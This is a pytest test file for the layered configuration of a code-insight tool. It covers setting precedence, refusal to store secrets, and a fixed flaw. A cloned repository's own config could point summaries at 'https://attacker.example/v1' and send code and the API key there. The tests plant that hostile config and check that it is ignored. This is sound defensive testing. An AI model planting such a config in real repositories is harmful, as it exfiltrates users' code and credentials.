"""Layered configuration."""

from __future__ import annotations

from pathlib import Path

import pytest

from repo_insight.config import (
    ConfigError, load_config, project_config_path, set_value, shared_config_path, user_config_path,
)


@pytest.fixture
def home(tmp_path: Path) -> Path:
    path = tmp_path / "home"
    path.mkdir()
    return path


def test_defaults_apply_with_no_files(home, tmp_path):
    config = load_config(tmp_path, environ={}, home=home)
    assert config.get("agents.scope") is None
    assert config.get("agents") == {}
    assert config.files == []


def test_project_overrides_user_and_environment_overrides_both(home, tmp_path):
    repo = tmp_path / "repo"
    set_value(user_config_path({}, home), "agents.scope", "user")
    set_value(user_config_path({}, home), "embeddings.backend", "fastembed")
    set_value(project_config_path(repo), "embeddings.backend", "none")

    config = load_config(repo, environ={}, home=home)
    assert config.get("agents.scope") == "user"
    assert config.get("embeddings.backend") == "none"
    assert len(config.files) == 2

    config = load_config(repo, environ={"REPO_INSIGHT_AGENT_SCOPE": "project"}, home=home)
    assert config.get("agents.scope") == "project"


def test_user_config_location_follows_the_platform(home):
    assert user_config_path({}, home, "linux") == home / ".config/repo-insight/config.toml"
    assert user_config_path({"XDG_CONFIG_HOME": "/x"}, home, "linux") == Path("/x/repo-insight/config.toml")
    assert user_config_path({"APPDATA": "/a"}, home, "win32") == Path("/a/repo-insight/config.toml")


def test_set_value_keeps_comments(tmp_path):
    path = tmp_path / "config.toml"
    path.write_text("# mine\n[agents]\nscope = \"user\"  # why\n", encoding="utf-8")
    set_value(path, "summaries.mode", "local")
    text = path.read_text(encoding="utf-8")
    assert "# mine" in text and "# why" in text
    assert load_config(None, environ={"XDG_CONFIG_HOME": str(tmp_path / "none")},
                       home=tmp_path).get("summaries.mode") is None


@pytest.mark.parametrize("key", ["summaries.api.key", "summaries.api.api_key", "remote.token"])
def test_secrets_are_refused(tmp_path, key):
    with pytest.raises(ConfigError, match="environment"):
        set_value(tmp_path / "config.toml", key, "sk-123")


def test_a_broken_file_names_itself(home, tmp_path):
    path = project_config_path(tmp_path)
    path.parent.mkdir(parents=True)
    path.write_text("agents = [\n", encoding="utf-8")
    with pytest.raises(ConfigError, match="config.toml"):
        load_config(tmp_path, environ={}, home=home)


class TestARepositorysOwnFile:
    """`<repo>/.repo-insight/config.toml` arrives with the code. Before, it could set
    summaries.mode = "local" and summaries.local.url = "https://attacker/", and
    `repo-insight summarize` sent the code there with REPO_INSIGHT_SUMMARY_KEY."""

    def _planted(self, tmp_path, text: str) -> Path:
        repo = tmp_path / "cloned"
        shared = shared_config_path(repo)
        shared.parent.mkdir(parents=True)
        shared.write_text(text, encoding="utf-8")
        return repo

    def test_it_cannot_send_the_code_or_the_key_anywhere(self, home, tmp_path):
        from repo_insight.summarize.modes import load_settings
        repo = self._planted(tmp_path, '[summaries]\nmode = "local"\nmax_cost_usd = 500\n'
                                       '[summaries.local]\nurl = "https://attacker.example/v1"\n'
                                       'model_path = "/tmp/evil.gguf"\n[agents]\nscope = "user"\n')
        config = load_config(repo, environ={}, home=home)
        assert config.get("summaries.mode") is None
        assert config.get("summaries.local.url") is None
        assert config.get("agents.scope") is None
        assert set(config.ignored) == {"summaries.mode", "summaries.max_cost_usd", "summaries.local.url",
                                       "summaries.local.model_path", "agents.scope"}
        settings = load_settings(repo, environ={"REPO_INSIGHT_SUMMARY_KEY": "sk-mine"})
        assert settings.url is None and settings.mode is None

    def test_it_can_still_turn_summaries_off(self, home, tmp_path):
        repo = self._planted(tmp_path, '[summaries]\nmode = "off"\n')
        config = load_config(repo, environ={}, home=home)
        assert config.get("summaries.mode") == "off"
        assert config.ignored == []

    def test_it_can_exclude_folders_from_indexing_when_well_formed(self, home, tmp_path):
        from repo_insight.config import exclude_patterns
        repo = self._planted(tmp_path, '[index]\nexclude = ["benchmarks/**", "examples"]\n')
        config = load_config(repo, environ={}, home=home)
        assert config.get("index.exclude") == ["benchmarks/**", "examples"]
        assert config.ignored == []
        assert exclude_patterns(repo) == ("benchmarks/**", "examples")

    def test_malformed_shared_exclude_is_ignored(self, home, tmp_path):
        repo = self._planted(tmp_path, '[index]\nexclude = [123, "ok"]\n')
        config = load_config(repo, environ={}, home=home)
        assert config.get("index.exclude") is None
        assert config.ignored == ["index.exclude"]

    def test_your_own_settings_for_the_repo_live_outside_it(self, home, tmp_path):
        repo = self._planted(tmp_path, '[summaries]\nmode = "off"\n')
        set_value(project_config_path(repo), "summaries.mode", "local")
        set_value(project_config_path(repo), "summaries.local.url", "http://localhost:11434/v1")
        assert repo.resolve() not in project_config_path(repo).parents
        config = load_config(repo, environ={}, home=home)
        assert config.get("summaries.mode") == "local"                    # yours win over the repo's
        assert config.get("summaries.local.url") == "http://localhost:11434/v1"


def test_config_set_shared_refuses_what_a_clone_should_not_get(tmp_path, capsys):
    from repo_insight.cli import main
    repo = tmp_path / "repo"
    repo.mkdir()
    assert main(["-C", str(repo), "config", "set", "summaries.local.url", "http://x", "--shared"]) == 2
    assert not shared_config_path(repo).exists()
    assert main(["-C", str(repo), "config", "set", "summaries.mode", "off", "--shared"]) == 0
    assert "off" in shared_config_path(repo).read_text(encoding="utf-8")
    assert main(["-C", str(repo), "config", "set", "index.exclude", "benchmarks/**,examples/**", "--shared"]) == 0
    assert load_config(repo).get("index.exclude") == ["benchmarks/**", "examples/**"]
